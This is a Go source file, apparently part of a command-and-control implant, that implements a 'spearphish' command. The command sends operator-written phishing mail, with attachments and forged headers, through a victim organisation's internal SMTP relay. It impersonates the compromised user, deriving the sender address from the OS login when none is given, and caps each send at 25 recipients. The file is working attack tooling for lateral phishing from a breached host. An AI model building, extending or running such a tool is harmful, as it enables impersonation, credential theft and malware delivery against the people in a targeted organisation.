//go:build !nocap_mail

package command

import (
	"context"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"os"
	"os/user"
	"strings"

	"internal/sync-mesh/pkg/mail"
)

// maxSpearphishRecipients caps the recipient set of a single send. This is the
// P5 (operator-controlled blast radius) guard in the data plane: the primitive
// is for TARGETED internal spear-phishing, not campaigns, so a payload asking to
// mail an implausible number of people is refused rather than delivered.
const maxSpearphishRecipients = 25

// spearphishPayload is the wire shape: the fully-rendered message the controller
// built (subject/body/attachments already resolved from any template), plus
// optional relay/discovery hints. The rascal only discovers the relay, fills a
// best-effort From if the operator left it blank, enforces the recipient cap,
// and sends over the target's own SMTP relay.
type spearphishPayload struct {
	From        string            `json:"from,omitempty"`
	To          []string          `json:"to"`
	CC          []string          `json:"cc,omitempty"`
	Subject     string            `json:"subject"`
	Body        string            `json:"body"`
	ContentType string            `json:"content_type,omitempty"`
	Attachments []mail.Attachment `json:"attachments,omitempty"`
	Headers     map[string]string `json:"headers,omitempty"`
	Relay       string            `json:"relay,omitempty"`  // manual "host:port" override
	Domain      string            `json:"domain,omitempty"` // discovery hint (else derived from From/To)
	EHLOHost    string            `json:"ehlo,omitempty"`   // EHLO name (else the target's hostname)
}

// SpearphishCommand delivers a single operator-authored mail through the
// target's internal SMTP relay using the compromised user's identity. See
// pkg/mail for the send mechanism and the honesty contract (RestGaps).
type SpearphishCommand struct{}

func NewSpearphishCommand() *SpearphishCommand { return &SpearphishCommand{} }

func (c *SpearphishCommand) Name() string { return "spearphish" }

func (c *SpearphishCommand) Description() string {
	return "Send one internal spear-phish through the target's own SMTP relay (as the compromised user)"
}

// Execute expects rawArgs = base64(json(spearphishPayload)).
func (c *SpearphishCommand) Execute(ctx context.Context, rawArgs string) (string, error) {
	rawArgs = strings.TrimSpace(rawArgs)
	if rawArgs == "" {
		return "", fmt.Errorf("usage: spearphish <base64-json-payload>")
	}
	blob, err := base64.StdEncoding.DecodeString(rawArgs)
	if err != nil {
		return "", fmt.Errorf("spearphish: decode payload: %w", err)
	}
	var p spearphishPayload
	if err := json.Unmarshal(blob, &p); err != nil {
		return "", fmt.Errorf("spearphish: parse payload: %w", err)
	}

	// --- Scope guard (P5) ---
	total := len(p.To) + len(p.CC)
	if total == 0 {
		return "", fmt.Errorf("spearphish: no recipients")
	}
	if total > maxSpearphishRecipients {
		return "", fmt.Errorf("spearphish: %d recipients exceeds the targeted-send cap of %d — this is a spear-phish primitive, not a campaign engine (split into smaller, explicit sends)", total, maxSpearphishRecipients)
	}
	if strings.TrimSpace(p.Subject) == "" || strings.TrimSpace(p.Body) == "" {
		return "", fmt.Errorf("spearphish: empty subject or body")
	}

	// --- From identity ---
	var notes []string
	from := strings.TrimSpace(p.From)
	if from == "" {
		derived, note := deriveFrom(p)
		from = derived
		if note != "" {
			notes = append(notes, note)
		}
	}
	if from == "" {
		return "", fmt.Errorf("spearphish: no From address and could not derive one — pass --from <user>@<domain>")
	}

	// --- Relay ---
	var relay *mail.Relay
	if strings.TrimSpace(p.Relay) != "" {
		relay, err = mail.ParseRelay(p.Relay)
		if err != nil {
			return "", err
		}
	} else {
		domain := firstNonEmptyStr(p.Domain, mail.DomainOf(from))
		if domain == "" && len(p.To) > 0 {
			domain = mail.DomainOf(p.To[0])
		}
		if domain == "" {
			return "", fmt.Errorf("spearphish: cannot determine domain for relay discovery — pass --smtp-relay host:port")
		}
		relay, err = mail.DiscoverRelay(domain)
		if err != nil {
			return "", fmt.Errorf("%w (or pass --smtp-relay host:port)", err)
		}
	}

	ehlo := strings.TrimSpace(p.EHLOHost)
	if ehlo == "" {
		if h, herr := os.Hostname(); herr == nil {
			ehlo = h
		}
	}

	msg := &mail.Message{
		From:        from,
		To:          p.To,
		CC:          p.CC,
		Subject:     p.Subject,
		Body:        p.Body,
		ContentType: p.ContentType,
		Attachments: p.Attachments,
		Headers:     p.Headers,
		EHLOHost:    ehlo,
	}

	if err := mail.SendNow(relay, msg); err != nil {
		return "", err
	}

	var out strings.Builder
	fmt.Fprintf(&out, "spearphish: sent via %s\n", relay.String())
	fmt.Fprintf(&out, "  From:    %s\n", from)
	fmt.Fprintf(&out, "  To:      %s\n", strings.Join(p.To, ", "))
	if len(p.CC) > 0 {
		fmt.Fprintf(&out, "  Cc:      %s\n", strings.Join(p.CC, ", "))
	}
	fmt.Fprintf(&out, "  Subject: %s\n", p.Subject)
	if len(p.Attachments) > 0 {
		names := make([]string, len(p.Attachments))
		for i, a := range p.Attachments {
			names[i] = a.Name
		}
		fmt.Fprintf(&out, "  Attach:  %s\n", strings.Join(names, ", "))
	}
	for _, n := range notes {
		fmt.Fprintf(&out, "  ⚠ %s\n", n)
	}
	return strings.TrimRight(out.String(), "\n"), nil
}

// deriveFrom makes a best-effort <login>@<domain> when the operator didn't set
// --from. This is honestly unreliable: the OS login name is frequently NOT the
// mail local-part (mmuster vs max.mustermann), so it always emits a warning.
func deriveFrom(p spearphishPayload) (addr, note string) {
	domain := firstNonEmptyStr(p.Domain, mail.DomainOf(p.Relay))
	if domain == "" && len(p.To) > 0 {
		domain = mail.DomainOf(p.To[0])
	}
	if domain == "" {
		return "", ""
	}
	login := ""
	if u, err := user.Current(); err == nil {
		login = u.Username
		// Strip a Windows DOMAIN\ prefix.
		if i := strings.LastIndex(login, `\`); i >= 0 {
			login = login[i+1:]
		}
	}
	if login == "" {
		return "", ""
	}
	return login + "@" + domain,
		fmt.Sprintf("From derived as %s@%s from the OS login — verify it matches the user's real mail address (login name often differs); set --from to be sure", login, domain)
}

func firstNonEmptyStr(ss ...string) string {
	for _, s := range ss {
		if strings.TrimSpace(s) != "" {
			return strings.TrimSpace(s)
		}
	}
	return ""
}
